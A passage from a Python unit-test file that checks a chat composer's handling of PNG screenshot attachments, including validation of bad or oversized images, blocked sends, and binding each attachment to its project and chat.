            self.assertEqual(V.composer_submission(empty, True, Upload(self.PNG)), (None, None, ""))

    def test_with_the_control_open_a_valid_png_goes_with_the_message(self):
        message, attachment, problem = V.composer_submission("What is visible?", True, Upload(self.PNG))
        self.assertEqual((message, attachment, problem), ("What is visible?", self.PNG, ""))
        self.assertIs(type(attachment), bytes)

    def test_with_the_control_open_the_text_is_never_sent_alone(self):
        oversized = Upload(png(size=attachments.MAX_BYTES + 1))
        for upload, why in ((None, V.CHOOSE_PNG), (Upload(b"not a picture"), attachments.NOT_PNG),
                            (Upload(self.PNG[:-4]), attachments.DAMAGED), (oversized, attachments.TOO_LARGE),
                            (Upload(png(declared=(9000, 9))), attachments.TOO_MANY_PIXELS)):
            with self.subTest(why):
                self.assertEqual(V.held_screenshot(upload), (None, why))
                self.assertEqual(V.composer_submission("What is visible?", True, upload),
                                 (None, None, why + " Nothing was sent."))
        self.assertEqual(oversized.reads, 0)  # Refused by its size, before its bytes are copied.

    def test_a_connection_that_no_longer_takes_screenshots_blocks_the_send_until_the_screenshot_is_removed(self):
        staged = Upload(self.PNG)
        self.assertEqual(V.held_screenshot(staged, supported=False), (None, V.ATTACH_UNSUPPORTED))
        self.assertEqual(V.composer_submission("What is visible?", True, staged, supported=False),
                         (None, None, V.ATTACH_UNSUPPORTED + " Nothing was sent."))
        self.assertEqual(staged.reads, 0)
        # Removing it closes the control. Only then does the text go alone, because the operator said so.
        self.assertEqual(V.composer_submission("What is visible?", False, staged, supported=False),
                         ("What is visible?", None, ""))

    def test_a_screenshot_attached_in_another_project_or_chat_is_never_sent_from_this_one(self):
        staged = Upload(self.PNG)
        self.assertEqual(V.composer_submission("What is visible?", True, staged, bound=False),
                         (None, None, V.ATTACH_MOVED + " Nothing was sent."))
        self.assertEqual(staged.reads, 0)
        self.assertIs(V.attached_here(["reading-room", "c1"], "reading-room", "c1"), True)
        for project, chat in (("pantry-planner", "c1"), ("reading-room", "c2"), ("reading-room", None)):
            self.assertIs(V.attached_here(["reading-room", "c1"], project, chat), False)
        self.assertIs(V.attached_here(["reading-room", None], "reading-room", None), True)  # A chat not yet started.
        self.assertIs(V.attached_here(None, "reading-room", None), False)

    def test_a_turn_says_when_a_screenshot_came_with_it(self):
        self.assertEqual(V.sent_note({"message": "x", "attachment": attachments.marker()}), "Screenshot attached (not kept)")
        self.assertEqual(V.sent_note({"message": "x"}), "")


if __name__ == "__main__":
    unittest.main()
